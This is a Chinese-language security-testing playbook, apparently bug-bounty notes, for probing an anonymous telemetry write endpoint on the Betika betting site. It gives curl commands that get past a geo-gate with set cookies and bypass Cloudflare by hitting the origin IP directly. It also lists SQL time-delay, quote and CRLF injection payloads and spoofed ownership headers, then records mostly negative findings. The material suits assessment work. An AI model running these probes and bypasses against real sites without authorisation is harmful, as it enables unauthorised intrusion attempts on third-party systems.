## 适用条件
目标存在匿名可达的写类型端点（遥测 / 埋点 / 日志 / 统计 add），返回 2xx 并回显请求字段。

## 前置（Betika /lite 实例）
- www 边缘有地域门禁：必须带 Cookie `btk-geo-country=KE; btk-lang-cn=en-ke; btkckie=1`；不带时只有 ~6KB 封锁页。先打 `/lite/en-ke/login`，body 到 ~200KB 且含表单即门禁已绕过。
- 无 WAF 同代码镜像：`dig` 同品牌的 .co.tz / 全国域名，取 GCP LB 直连 IP（`openssl s_client -servername <domain>` 看 issuer 是 Google Trust Services 而非 Cloudflare），用 `--resolve` + `--noproxy '*'` 直连，零 Cookie。方法/长度对照在镜像侧做，避免 CF 把 DELETE/OPTIONS 吃掉。
- 零账号 / 零 Token / 无需请求体。

## 最小复现（3 发定性）
```bash
CK='btk-geo-country=KE; btk-lang-cn=en-ke; btkckie=1'
# ① 基线：匿名 GET 即受理
curl -sk --http1.1 -D - -b "$CK" 'https://<HOST>/lite/en-ke/dimensions/add?ck=1'
# HTTP/1.1 201 Created / X-Powered-By: PHP/7.2.34
# {"log":{"width":null,"height":null,"profile_id":null,"user_agent":null}}

# ② 字段可控：短名 w→width、h→height、ua→user_agent
curl -sk --http1.1 -b "$CK" 'https://<HOST>/lite/en-ke/dimensions/add?ck=1&w=1111&h=2222&ua=SENTINEL-UA'
# 201 {"log":{"width":"1111","height":"2222","profile_id":null,"user_agent":"SENTINEL-UA"}}

# ③ 归属不可指定 + 无回读
curl -sk -b "$CK" -G 'https://<HOST>/lite/en-ke/dimensions/add' -d 'ck=1' -d 'id=1' -d 'uid=1' -d 'profile_id=1' \
     -H 'X-Profile-Id: 1' -H 'X-User-Id: 1'   # profile_id 恒 null
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' -b "$CK" 'https://<HOST>/lite/en-ke/dimensions'   # 200 0
```
镜像侧（无 CF）：
```bash
curl -sk --noproxy '*' --resolve '<MIRROR>:443:<IP>' \
  'https://<MIRROR>/lite/dimensions/add?ck=1&w=12%2734&h=5%276&ua=SENT%27UA%22--'
# 201，引号/双引号原样回显，无 500/栈/SQL 报错
```

## 判定矩阵（每条一发即可定性，成本 <10 请求）
1. 方法面：`-X DELETE` / `-X OPTIONS` / `-X PUT` / `-X POST`
   - 同 2xx 且回显同结构 → 应用层无方法白名单（可被任意载体触发）
   - 411 Length Required → 拦截点在 Google 前置/GCLB 层，不是应用
2. 参数位置：query vs `-d "w=1&h=1&ua=x"` vs `Content-Type: application/json`
   - query 与 form 等效 → 任意表单/图片可触发；JSON 全 null → 只解析 form/query
3. 长度：query 侧 8KB 看是否 414；body 侧 64KB 看是否 201 且全量回显
   - body 全量受理 → 单条可放大，落库/落盘膨胀要计入
4. 参数类型：`w[]=1` → 回显 `["1"]`
   - 数组被直接序列化 → **回显体由请求参数构造**，不是数据库回读；"写入成功"的 201 不能当作持久化证据
5. 注入时延：`w=9' AND SLEEP(3)-- -` / `w=9'||pg_sleep(3)--`，对照基线耗时
   - 差值 <0.1s → 无 SQL 注入；引号原样回显且无 SQL 报错签名，一致判定阴性
6. 回读 / 归属：
   - 试列表页：`/lite/dimensions`、`/lite/dimensions/list`、`/lite/api/dimensions`，看是否 200 有体
   - 试归属参数：16 个候选名（id/i/u/uu/pi/pf/profileId/profileid/acc/account/uid/p/pid/user/userid/profile/pr）+ Cookie（profile_id/uid/user_id）+ `X-Profile-Id/X-User-Id/X-User-Agent` 头；恒 null → 归属由服务端会话派生，不可伪造
7. 附加：`ua=AAA%0d%0aINJECTED` 看 CRLF 是否保留（日志行伪造前提，落地仍需能读日志）

## 本次实测结论（可照抄的判据）
- 匿名 GET 即 201 → 写路由无鉴权/无 CSRF/不限方法。
- w/h/ua 原样回显、`w[]=1` 回 `["1"]`、64KB body 全量回显（Content-Length 65604）→ 客户端字段被直接采信，响应由参数构造。
- `w=9' AND SLEEP(3)-- -` 0.437s vs 基线 0.385s → 无时延，无注入。
- `profile_id` 恒 null（16 参数名 + Cookie + 头全覆盖）→ 归属不可指定。
- `/lite/dimensions`、`/dimensions/list`、`/api/dimensions` 全 200/0B，哨兵 0 命中 → 无匿名回读，持久化无法外部证实。
- 结论文本模板："匿名写成立（observed）：方法 A/B/C 均受理、query 与 form 等效、body 侧 64KB 全量受理；但归属字段由服务端派生不可指定、注入时延阴性、读取面 0 字节。落地上限 = 匿名垃圾行写入 / 日志污染，维持 low。"

## 失败时的常见原因
- 不带门禁 Cookie 打 www → 只拿到封锁页；先用 ~200KB 登录页做阳性对照。
- 配了系统代理还加 `--resolve` → 代理忽略 resolve，打到别的后端得假阴性；加 `--noproxy '*'`。
- POST/PUT 不带 Content-Length → 411，这是 GCLB 层拦截，不代表应用拒绝；换 `-d` 或 GET 复测。
- 把 201 当写入成功 → 回显与原请求逐字节一致（含数组、CRLF、超长值）说明是回显构造，不能作为持久化证据。
- 大规模写入属资源消耗类动作，要控量（单点 <10 请求即可定性，这里每主机 6 次、≤1 req/s）。